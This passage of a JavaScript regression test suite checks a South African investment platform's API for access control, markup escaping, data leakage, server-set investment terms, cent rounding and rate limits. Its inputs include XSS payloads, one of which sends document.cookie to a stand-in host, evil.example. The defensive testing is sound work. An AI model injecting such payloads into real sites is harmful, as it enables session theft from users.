    r = await call('PATCH', '/api/change-requests/' + crId, T.jnr, { status: 'approved' });
    let cr = await one('SELECT status FROM change_requests WHERE id = $1', [crId]);
    ok('the person who raised it cannot approve it', r.status === 403 && cr.status === 'pending', `HTTP ${r.status}, status ${cr.status}`);
    r = await call('PATCH', '/api/change-requests/' + crId, T.lead, { status: '<img src=x onerror=alert(1)>' });
    cr = await one('SELECT status FROM change_requests WHERE id = $1', [crId]);
    ok('a reviewer cannot set a status that is not one of the five', r.status === 400 && cr.status === 'pending', `HTTP ${r.status}, status ${cr.status}`);
    r = await call('PATCH', '/api/change-requests/' + crId, T.lead, { status: 'approved', admin_notes: 'Go ahead.' });
    cr = await one('SELECT status, admin_notes FROM change_requests WHERE id = $1', [crId]);
    ok('a reviewer approves it', r.status === 200 && cr.status === 'approved' && cr.admin_notes === 'Go ahead.', `HTTP ${r.status} ${JSON.stringify(cr)}`);

    for (const p of ['/api/products/foxess-ping', '/api/products/solar-device?sn=ABC123']) {
      const a = await call('GET', p, null), b = await call('GET', p, T.atk);
      ok(`${p.split('?')[0].split('/').pop()}: not without signing in, and not for a client`, a.status === 401 && b.status === 403, `${a.status} / ${b.status}`);
    }
    r = await call('GET', '/api/products/foxess-ping', T.jnr);
    ok('  staff still reach the inverter diagnostics', r.status === 200 && r.body.ok === false && /FOXESS_API_KEY/.test(r.body.error || ''), `HTTP ${r.status} ${JSON.stringify(r.body).slice(0, 120)}`);
    r = await call('GET', '/api/products', null);
    ok('  and the public product list is still public', r.status === 200, `HTTP ${r.status}`);

    /* ═══ 5. Text from outside ══════════════════════════════════════ */
    section('what strangers and clients type is stored as text, not as markup');
    const XSS = '<img src=x onerror="fetch(`//evil.example/`+document.cookie)">';
    r = await call('POST', '/api/analytics/signup-friction', null, { events: [
      { session_id: 'rfcheck0001', event_type: 'field_error', step: 1, field_name: XSS, error_message: XSS, device_type: '<b>x</b>', client_type: "'><i>" },
      { session_id: 'rfcheck0001', event_type: 'field_error', step: 2, field_name: 'email', error_message: 'Please enter a valid email address' },
    ] });
    rows = (await db.query(`SELECT field_name, error_message, device_type, client_type FROM signup_friction_events WHERE session_id = 'rfcheck0001' ORDER BY step`)).rows;
    const marks = /[<>"'`]/;
    ok('the sign-up error log takes what an anonymous visitor sends', r.status === 200 && rows.length === 2, `HTTP ${r.status}, ${rows.length} rows`);
    ok('  with no angle bracket, quote or backtick left in any field',
       rows.length === 2 && !Object.values(rows[0]).some(v => marks.test(String(v))), JSON.stringify(rows[0]));
    ok('  and an ordinary error message is kept whole', rows.length === 2 && rows[1].error_message === 'Please enter a valid email address' && rows[1].field_name === 'email', JSON.stringify(rows[1]));
    const sinks = [];
    for (const evt of ['modal_opened', 'fee_shown', 'abandoned']) {
      const x = await call('POST', '/api/analytics/invest-funnel', T.atk, { event_type: evt, pool_id: XSS, product_type: XSS, stage: XSS });
      if (x.status === 200) sinks.push(evt);
    }
    rows = (await db.query(`SELECT pool_id, product_type, stage FROM invest_funnel_events WHERE investor_id = $1`, [ATK])).rows;
    ok('the investment funnel a client reports into is the same',
       sinks.length === 3 && rows.length === 3 && !rows.some(x => Object.values(x).some(v => marks.test(String(v)))), `${sinks.length} accepted, ${JSON.stringify(rows[0] || null)}`);
    r = await call('POST', '/api/testimonials', T.atk, { rating: 5, body: 'A perfectly reasonable piece of feedback about the service.', product_label: `Solar ${XSS} ${'and a great deal more '.repeat(12)}` });
    const tm = await one('SELECT product_label, body FROM testimonials WHERE investor_id = $1', [ATK]);
    ok('a review\'s product name — printed on the staff screen and then the home page — carries no markup',
       r.status === 200 && !!tm && !marks.test(tm.product_label) && /^Solar /.test(tm.product_label) && tm.product_label.length <= 80, `HTTP ${r.status} ${JSON.stringify(tm)}`);
    r = await call('POST', '/api/testimonials', T.atk, { rating: 4, body: 'A perfectly reasonable piece of feedback about the service.', product_label: { toString: 1 } });
    ok('  and one that is not text at all is stored as none', r.status === 200 && (await one('SELECT product_label FROM testimonials WHERE investor_id = $1', [ATK])).product_label === null, `HTTP ${r.status}`);

    const reg = async email => call('POST', '/api/auth/register', null, { email, firstName: 'A', lastName: 'B' });
    /* Ten attempts an hour from one address is the route's own limit, and
       this stays inside it: seven that must be refused, three that must not. */
    const refusedEmails = ['<img src=x onerror=alert(1)>@a.co', '"><svg/onload=alert(1)>@evil.example', 'a b@example.com', 'x@y',
                           'a@b.c', 'x'.repeat(250) + '@a.co', 'a(b)@c`d.co'];
    const let_in = [];
    for (const e of refusedEmails) { const x = await reg(e); if (!(x.status === 400 && /email/i.test(x.body.error || ''))) let_in.push(`${e.slice(0, 30)} → ${x.status} ${x.body.error}`); }
    ok('registration refuses an "email address" that is markup, or not an address', let_in.length === 0, let_in.join(' | '));
    const turned = [];
    for (const e of ["o'brien@example.co.za", 'first.last+tag@sub.example.org', 'UPPER@Example.COM']) {
      const x = await reg(e);
      if (!(x.status === 400 && /password/i.test(x.body.error || ''))) turned.push(`${e} → ${x.status} ${x.body.error}`);
    }
    ok('  and still takes real ones, an apostrophe included', turned.length === 0, turned.join(' | '));
    ok('  none of which created an account', (await db.query(`SELECT 1 FROM users WHERE email ILIKE '%example.co.za' OR email ILIKE '%@a.co'`)).rowCount === 0);

    /* The screens that print these. check-markup-interpolation reads every
       template in the consoles; these three are the ones it cannot see. */
    const mainJs = fs.readFileSync(path.join(ROOT, 'js/main.js'), 'utf8');
    const tcard = mainJs;
    ok('the home page escapes a review before printing it',
       /const _h\s*=/.test(mainJs) && ['body', 'display_name', 'product_label', 'initials'].every(f => new RegExp('_h\\(\\s*t\\.' + f).test(tcard))
       && !/\$\{\s*t\.(body|display_name|product_label|initials)\s*\}/.test(tcard), 'js/main.js testimonial cards');
    const crPage = fs.readFileSync(path.join(ROOT, 'team/change-requests.html'), 'utf8');
    ok('the change-request page escapes the status and priority it prints',
       /* every ${…} that mentions r.status or r.priority begins with esc( */
       /* (a comparison — r.status===s — prints nothing and is left out) */
       (() => { const subs = (crPage.match(/\$\{[^}]*\br\.(status|priority)\b[^}]*\}/g) || []).filter(x => !/\br\.(status|priority)\s*[!=]==/.test(x));
                return subs.length >= 8 && subs.every(x => /^\$\{\s*esc\(/.test(x)); })(),
       (crPage.match(/\$\{[^}]*\br\.(status|priority)\b[^}]*\}/g) || []).filter(x => !/^\$\{\s*esc\(/.test(x) && !/[!=]==/.test(x)).join(' '));

    /* ═══ 6. Answers that said too much ═════════════════════════════ */
    section('an answer carries what its reader needs and no more');
    r = await call('POST', '/api/auth/staff-lookup', null, { email: 'emp-rf-pe@rf.example.test' });
    const e = r.body.employee || {};
    const ALLOWED = ['first_name', 'last_name', 'email', 'role', 'avatar_initials', 'avatar_color', 'pin_set', 'totp_enabled'];
    ok('the staff sign-in lookup still greets the person', r.status === 200 && e.email === 'emp-rf-pe@rf.example.test' && e.first_name === 'Check' && e.pin_set === true && 'totp_enabled' in e,
       `HTTP ${r.status} ${JSON.stringify(r.body).slice(0, 200)}`);
    ok('  and tells an anonymous caller nothing else — not the id, the level, the department or the tools granted',
       r.status === 200 && Object.keys(e).length > 0 && Object.keys(e).every(k => ALLOWED.includes(k)), Object.keys(e).filter(k => !ALLOWED.includes(k)).join(', '));
    ok('  the page it serves reads only what is still sent',
       (() => { const pg = fs.readFileSync(path.join(ROOT, 'team/login.html'), 'utf8');
                const used = new Set([...pg.matchAll(/_foundEmployee\??\.(\w+)/g)].map(m => m[1]));
                return used.size > 0 && [...used].every(k => ALLOWED.includes(k)); })(),
       'team/login.html reads a field of the lookup that the lookup no longer returns');
    r = await call('POST', '/api/auth/staff-lookup', null, { email: 'nobody@rf.example.test' });
    ok('  an address that is not staff gets the same shrug as before', r.status === 200 && !r.body.employee);

    r = await call('GET', '/api/fica/status/' + ATK, T.atk);
    ok('a client reads their own FICA status', r.status === 200 && r.body.investor && r.body.investor.id === ATK && (r.body.checks || []).length === 1, `HTTP ${r.status}`);
    ok('  without what the sanctions screen said about them, or why they were sent for review',
       r.status === 200 && !('fica_manual_reason' in r.body.investor) && !('last_sanctions_check' in r.body.investor)
       && !(r.body.checks || []).some(x => 'sanctions_check_status' in x) && !/sanction/i.test(JSON.stringify(r.body)), JSON.stringify(r.body).slice(0, 300));
    r = await call('GET', '/api/fica/status/' + VIC, T.atk);
    ok('  and nobody else\'s', r.status === 403, `HTTP ${r.status}`);
    r = await call('GET', '/api/fica/status/' + ATK, T.admin);
    ok('  compliance still see all of it', r.status === 200 && /sanctions match/i.test(r.body.investor.fica_manual_reason || '') && r.body.checks[0].sanctions_check_status === 'match',
       JSON.stringify(r.body).slice(0, 300));

    /* ═══ 7. Terms and amounts are the server's ═══════════════════ */
    section('an investment\'s terms are the pool\'s, whatever the request says');
    await db.query(`
      INSERT INTO investment_pools (id, name, product_type, status, annual_rate, term_months,
                                    start_date, end_date, maturity_date, min_investment)
      VALUES ('RF-POOL-A', 'Review Pool A', 'short_term', 'open', 0.09, 12, CURRENT_DATE - 5, CURRENT_DATE + 20, CURRENT_DATE + 380, 100),
             ('RF-POOL-B', 'Review Pool B', 'solar',      'open', 0.12,  6, CURRENT_DATE - 5, CURRENT_DATE + 20, NULL,               100)`);
    await db.query(`UPDATE investors SET wallet_balance = 5000 WHERE id = ANY($1)`, [[ATK, VIC]]);
    const invRow = id => one(`SELECT pool_name, product_type, annual_rate::float AS rate, term_months, expected_return::float AS expected,
                                     amount::float AS amount, TO_CHAR(end_date, 'YYYY-MM-DD') AS end_ymd, TO_CHAR(start_date, 'YYYY-MM-DD') AS start_ymd, status
                                FROM investments WHERE id = $1`, [id]);
    const poolDates = await one(`SELECT TO_CHAR(maturity_date, 'YYYY-MM-DD') AS a_matures,
                                        TO_CHAR((CURRENT_DATE + INTERVAL '6 months')::date, 'YYYY-MM-DD') AS b_matures,
                                        TO_CHAR(CURRENT_DATE, 'YYYY-MM-DD') AS today FROM investment_pools WHERE id = 'RF-POOL-A'`);
    before = await wallet(VIC);
    r = await call('POST', '/api/tables/investments', T.vic, {
      id: 'RF-INV-1', investor_id: VIC, pool_id: 'RF-POOL-A', amount: 1000,
      annual_rate: 0.9, expected_return: 99999, term_months: 1, end_date: '2020-01-01',
      pool_name: 'A Better Pool', product_type: 'whatever', status: 'active', is_reinvestment: false });
    let iv = await invRow('RF-INV-1');
    ok('a client\'s investment is placed', r.status === 201 && !!iv && iv.amount === 1000 && (await wallet(VIC)) === before - 1010,
       `HTTP ${r.status} ${JSON.stringify(r.body).slice(0, 160)} wallet ${before} → ${await wallet(VIC)}`);
    ok('  at the pool\'s rate, not the 90% the request asked for', !!iv && iv.rate === 0.09, JSON.stringify(iv));
    ok('  for the pool\'s term', !!iv && iv.term_months === 12, JSON.stringify(iv));
    ok('  with the return that rate and term project — R90 on R1 000, not R99 999', !!iv && iv.expected === 90, JSON.stringify(iv));
    ok('  maturing when the pool matures, not in 2020', !!iv && iv.end_ymd === poolDates.a_matures && iv.start_ymd === poolDates.today, `${JSON.stringify(iv)} vs ${JSON.stringify(poolDates)}`);
    ok('  under the pool\'s own name and product', !!iv && iv.pool_name === 'Review Pool A' && iv.product_type === 'short_term', JSON.stringify(iv));
    r = await call('POST', '/api/tables/investments', T.vic, {
      id: 'RF-INV-2', investor_id: VIC, pool_id: 'RF-POOL-B', amount: 500, annual_rate: 0.12, expected_return: 30, term_months: 6,
      pool_name: 'Review Pool B', product_type: 'solar', status: 'active', is_reinvestment: false });
    iv = await invRow('RF-INV-2');
    ok('what the portal really sends is stored as it always was', r.status === 201 && !!iv && iv.rate === 0.12 && iv.term_months === 6 && iv.expected === 30 && iv.pool_name === 'Review Pool B',
       `HTTP ${r.status} ${JSON.stringify(iv)}`);
    ok('  and a pool with no maturity date of its own matures a term from today', !!iv && iv.end_ymd === poolDates.b_matures, `${iv && iv.end_ymd} vs ${poolDates.b_matures}`);
    before = await wallet(VIC);
    r = await call('POST', '/api/tables/investments', T.vic, {
      id: 'RF-INV-3', investor_id: VIC, amount: 1000, annual_rate: 5, expected_return: 5000, term_months: 1, end_date: poolDates.today, status: 'active' });
    ok('a client cannot place an investment in no pool at all', r.status === 400 && !(await invRow('RF-INV-3')) && (await wallet(VIC)) === before, `HTTP ${r.status} ${JSON.stringify(r.body)}`);
    r = await call('POST', '/api/tables/investments', emp('EMP-RF-LEAD', 'admin', 'lead', ['employee', 'admin']), {
      id: 'RF-INV-4', investor_id: VIC, pool_id: 'RF-POOL-A', amount: 200, annual_rate: 0.2, expected_return: 10, term_months: 3,
      pool_name: 'Review Pool A', product_type: 'short_term', status: 'active', start_date: poolDates.today });
    iv = await invRow('RF-INV-4');
    ok('staff placing a correction still set its terms', r.status === 201 && !!iv && iv.rate === 0.2 && iv.term_months === 3 && iv.expected === 10, `HTTP ${r.status} ${JSON.stringify(r.body).slice(0, 160)} ${JSON.stringify(iv)}`);

    section('money moves in whole cents');
    await db.query(`INSERT INTO sub_accounts (id, parent_investor_id, account_type, name, status, wallet_balance)
                    VALUES ('RF-SA-1', $1, 'savings', 'Check savings', 'active', 0)`, [VIC]);
    const saBal = async () => Number((await one(`SELECT wallet_balance FROM sub_accounts WHERE id = 'RF-SA-1'`)).wallet_balance);
    await db.query(`UPDATE investors SET wallet_balance = 1000 WHERE id = $1`, [VIC]);
    r = await call('POST', '/api/payments/wallet-transfer', T.vic, { sub_account_id: 'RF-SA-1', amount: '10.004' });
    const t1 = [await wallet(VIC), await saBal()];
    r2x = await call('POST', '/api/payments/wallet-transfer', T.vic, { sub_account_id: 'RF-SA-1', amount: 25.996 });
    const t2 = [await wallet(VIC), await saBal()];
    ok('a transfer of R10,004 moves R10,00 — out of one balance and into the other', r.status === 200 && t1[0] === 990 && t1[1] === 10, `HTTP ${r.status} ${JSON.stringify(t1)}`);
    ok('  and R25,996 moves R26,00', r2x.status === 200 && t2[0] === 964 && t2[1] === 36, `HTTP ${r2x.status} ${JSON.stringify(t2)}`);
    const tx = (await db.query(`SELECT amount::text AS a FROM transactions WHERE investor_id = $1 AND reference LIKE 'WT-%'`, [VIC])).rows.map(x => x.a);
    ok('  the ledger rows say the same', tx.length >= 2 && tx.every(a => /^\d+(\.\d{1,2})?0*$/.test(a)), JSON.stringify(tx));
    const odd = [];
    for (const a of ['Infinity', '1e999', 'NaN', 'abc', -50, 0, null]) {
      const x = await call('POST', '/api/payments/wallet-transfer', T.vic, { sub_account_id: 'RF-SA-1', amount: a });
      if (x.status !== 400) odd.push(`${a} → ${x.status}`);
    }
    ok('an amount that is not a finite, positive number moves nothing', odd.length === 0 && (await wallet(VIC)) === 964 && (await saBal()) === 36, odd.join(', '));

    r = await call('POST', '/api/gifts/send', T.vic, { recipientEmail: 'rf-atk@rf.example.test', amount: '50.004', message: 'For you' });
    ok('a gift of R50,004 takes R50,00 from the sender', r.status < 300 && (await wallet(VIC)) === 914, `HTTP ${r.status} ${JSON.stringify(r.body).slice(0, 160)} wallet ${await wallet(VIC)}`);
    const giftOdd = [];
    for (const a of ['Infinity', '1e999', 'NaN', -100]) {
      const x = await call('POST', '/api/gifts/send', T.vic, { recipientEmail: 'rf-atk@rf.example.test', amount: a });
      if (x.status !== 400) giftOdd.push(`${a} → ${x.status}`);
    }
    ok('  and a gift of infinity is refused as not a number, rather than as too much', giftOdd.length === 0 && (await wallet(VIC)) === 914, giftOdd.join(', '));

    const wdOdd = [];
    for (const a of ['Infinity', '1e999', 'NaN', -100, '0.004']) {
      const x = await call('POST', '/api/withdrawals/request', T.vic, { amount: a, bank_name: 'Test Bank', bank_account_number: '1234567890' });
      if (x.status !== 400 || !/positive number/.test(x.body.error || '')) wdOdd.push(`${a} → ${x.status} ${x.body.error}`);
    }
    ok('a withdrawal of infinity, or of less than half a cent, is not a withdrawal', wdOdd.length === 0 && (await wallet(VIC)) === 914, wdOdd.join(' | '));
    const wdSrc = fs.readFileSync(path.join(ROOT, 'server/routes/withdrawals.js'), 'utf8');
    ok('  and the amount it goes on to use is rounded to the cent first',
       /const numAmount = Math\.round\(parseFloat\(amount\) \* 100\) \/ 100;\s*if \(!amount \|\| !Number\.isFinite\(numAmount\) \|\| numAmount <= 0\)/.test(wdSrc)
       && (wdSrc.match(/parseFloat\(amount\)/g) || []).length === 1, 'server/routes/withdrawals.js');

    section('two public doors that cost somebody something each time they open');
    const join = email => call('POST', '/api/waitlist/international', null, { full_name: 'Pat Example', email, country: 'Kenya' });
    let sent = outbox.length;
    r = await join('pat@rf.example.test');
    await settle(300);
    ok('joining the international waitlist confirms by email', r.status === 200 && outbox.length === sent + 1 && outbox[outbox.length - 1].to === 'pat@rf.example.test',
       `HTTP ${r.status}, ${outbox.length - sent} sent`);
    sent = outbox.length;
    r = await join('pat@rf.example.test'); const again = await join('PAT@rf.example.test');
    await settle(300);
    ok('the same address again gets the same answer and no second email', r.status === 200 && again.status === 200 && outbox.length === sent
       && (await db.query(`SELECT 1 FROM international_waitlist WHERE email = 'pat@rf.example.test'`)).rowCount === 1, `${r.status}/${again.status}, ${outbox.length - sent} sent`);
    const j4 = await join('sam@rf.example.test'), j5 = await join('lee@rf.example.test');
    sent = outbox.length;
    const j6 = await join('kim@rf.example.test'), j7 = await join('ann@rf.example.test');
    await settle(300);
    ok('five an hour from one connection, and then no more', j4.status === 200 && j5.status === 200 && j6.status === 429 && j7.status === 429, [j4, j5, j6, j7].map(x => x.status).join('/'));
    ok('  the sixth sends nothing and saves nothing', outbox.length === sent
       && (await db.query(`SELECT 1 FROM international_waitlist WHERE email IN ('kim@rf.example.test', 'ann@rf.example.test')`)).rowCount === 0, `${outbox.length - sent} sent`);

    const look = () => call('GET', '/api/address/autocomplete?q=12+Main+Road', null);
    const seen = {};
    for (let i = 0; i < 240; i++) { const x = await look(); seen[x.status] = (seen[x.status] || 0) + 1; }
    const over = await look();
    ok('the address lookup answers 240 times in a quarter of an hour, not 2 000', !seen[429] && over.status === 429, `${JSON.stringify(seen)} then ${over.status}`);

    loud();
  } catch (err) {
    Object.assign(console, quiet);
    fail++;
    console.log(`  ✗ the check itself failed: ${err.stack || err.message}`);
  } finally {
    if (srv) await new Promise(r => srv.close(r));
    await db.end().catch(() => {});
  }
  console.log(`\n  ${pass} passed, ${fail} failed`);
  process.exit(fail ? 1 : 0);
})();
